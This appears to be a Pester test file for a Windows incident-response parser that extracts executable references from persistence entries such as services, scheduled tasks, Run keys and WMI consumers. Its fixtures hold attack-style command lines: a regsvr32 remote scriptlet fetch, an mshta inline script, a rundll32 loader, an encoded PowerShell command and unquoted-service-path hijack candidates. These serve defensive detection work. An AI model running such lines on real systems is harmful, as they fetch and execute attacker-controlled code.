$repositoryRoot = [IO.Path]::GetFullPath((Join-Path $PSScriptRoot '..'))
Import-Module (Join-Path $repositoryRoot 'src\Parsing\WinIR.Persistence.psm1') -Force

Describe 'Structured persistence-reference parser' {
    It 'treats an empty configured command as no executable reference' {
        @(Get-WinIRPersistenceReferences -CommandLine '' -SourceKind 'ServiceImage' -Source 'empty-fixture').Count | Should Be 0
    }

    It 'ignores an explicit empty command-line argument' {
        $rows = @(Get-WinIRPersistenceReferences -CommandLine 'cmd.exe "" /c whoami' -SourceKind ScheduledTask -Source 'empty-argument-fixture')
        @($rows | Where-Object { [string]::IsNullOrWhiteSpace([string]$_.RawValue) }).Count | Should Be 0
        @($rows | Where-Object { $_.Role -eq 'PrimaryExecutable' }).Count | Should Be 1
    }

    It 'parses a quoted service image and a shell-wrapped payload as distinct roles' {
        $quoted = @(Get-WinIRPersistenceReferences -CommandLine '"C:\Program Files\Vendor\agent.exe" --service' -SourceKind ServiceImage -Source 'Service Agent')
        @($quoted | Where-Object { $_.Role -eq 'PrimaryExecutable' -and $_.NormalizedPath -eq 'C:\Program Files\Vendor\agent.exe' }).Count | Should Be 1

        $wrapped = @(Get-WinIRPersistenceReferences -CommandLine 'cmd.exe /c "C:\Users\Public\payload.exe" -silent' -SourceKind ServiceImage -Source 'Service Wrapped')
        @($wrapped | Where-Object { $_.Role -eq 'PrimaryExecutable' -and $_.NormalizedPath -like '*\cmd.exe' }).Count | Should Be 1
        @($wrapped | Where-Object { $_.NormalizedPath -eq 'C:\Users\Public\payload.exe' }).Count | Should BeGreaterThan 0
        @($wrapped.NormalizedPath | Where-Object { $_ -eq 'C:\Users\Public\payload.exe' } | Select-Object -Unique).Count | Should Be 1
    }

    It 'surfaces every exploitable prefix of an unquoted service path' {
        $rows = @(Get-WinIRPersistenceReferences -CommandLine 'C:\Program Files\Vendor Agent\agent.exe -k' -SourceKind ServiceImage -Source 'Service Unquoted')
        $ambiguities = @($rows | Where-Object { $_.Role -eq 'UnquotedServicePathCandidate' })
        ($ambiguities.Count -ge 2) | Should Be $true
        @($ambiguities | Where-Object { $_.NormalizedPath -eq 'C:\Program.exe' }).Count | Should Be 1
        @($ambiguities | Where-Object { $_.NormalizedPath -eq 'C:\Program Files\Vendor.exe' }).Count | Should Be 1
    }

    It 'understands rundll32 and relative scheduled-task payload semantics' {
        $rundll = @(Get-WinIRPersistenceReferences -CommandLine 'rundll32.exe "C:\ProgramData\x\stage.dll",EntryPoint' -SourceKind StartupCommand -Source 'Run key')
        @($rundll | Where-Object { $_.Role -eq 'Payload' -and $_.NormalizedPath -eq 'C:\ProgramData\x\stage.dll' }).Count | Should Be 1

        $task = @(Get-WinIRPersistenceReferences -CommandLine 'wscript.exe scripts\login.vbs' -WorkingDirectory 'C:\ProgramData\Corp' -SourceKind ScheduledTask -Source 'Task Login')
        @($task | Where-Object { $_.NormalizedPath -eq 'C:\ProgramData\Corp\scripts\login.vbs' }).Count | Should Be 1
    }

    It 'decodes bounded PowerShell encoded commands without executing them' {
        $scriptText = '& "C:\Users\Public\encoded.ps1" -Mode IR'
        $encoded = [Convert]::ToBase64String([Text.Encoding]::Unicode.GetBytes($scriptText))
        $rows = @(Get-WinIRPersistenceReferences -CommandLine ("powershell.exe -NoProfile -EncodedCommand {0}" -f $encoded) -SourceKind ScheduledTask -Source 'Task Encoded')
        @($rows | Where-Object { $_.ReferenceType -eq 'EncodedCommand' -and $_.Fileless }).Count | Should Be 1
        @($rows | Where-Object { $_.Role -eq 'DecodedScriptLiteral' -and $_.NormalizedPath -eq 'C:\Users\Public\encoded.ps1' }).Count | Should Be 1
        (($rows | Where-Object { $_.ReferenceType -eq 'EncodedCommand' } | Select-Object -First 1).RawValue) | Should Match '^SHA256:[A-F0-9]{64}$'
        (@($rows | Where-Object { $_.RawValue -match [regex]::Escape($scriptText) }).Count) | Should Be 0
    }

    It 'retains LOLBin remote and inline payloads as fileless references' {
        $regsvr = @(Get-WinIRPersistenceReferences -CommandLine 'regsvr32.exe /s /n /u /i:https://example.invalid/a.sct scrobj.dll' -SourceKind StartupCommand -Source 'Run key')
        @($regsvr | Where-Object { $_.ReferenceType -eq 'RemoteUrl' -and $_.Remote }).Count | Should Be 1

        $mshta = @(Get-WinIRPersistenceReferences -CommandLine 'mshta.exe "javascript:close(new ActiveXObject(''WScript.Shell'').Run(''calc''))"' -SourceKind ScheduledTask -Source 'Task HTA')
        @($mshta | Where-Object { $_.ReferenceType -eq 'InlineScript' -and $_.Fileless }).Count | Should Be 1
    }

    It 'marks WMI ActiveScript bodies and extracts only bounded literal paths' {
        $rows = @(Get-WinIRPersistenceReferences -CommandLine 'CreateObject("WScript.Shell").Run "C:\ProgramData\wmi\runner.vbs"' -SourceKind WmiScriptConsumer -Source 'WMI consumer')
        @($rows | Where-Object { $_.Role -eq 'WmiScriptBody' -and $_.Fileless }).Count | Should Be 1
        @($rows | Where-Object { $_.NormalizedPath -eq 'C:\ProgramData\wmi\runner.vbs' }).Count | Should BeGreaterThan 0
        @($rows.NormalizedPath | Where-Object { $_ -eq 'C:\ProgramData\wmi\runner.vbs' } | Select-Object -Unique).Count | Should Be 1
    }
}
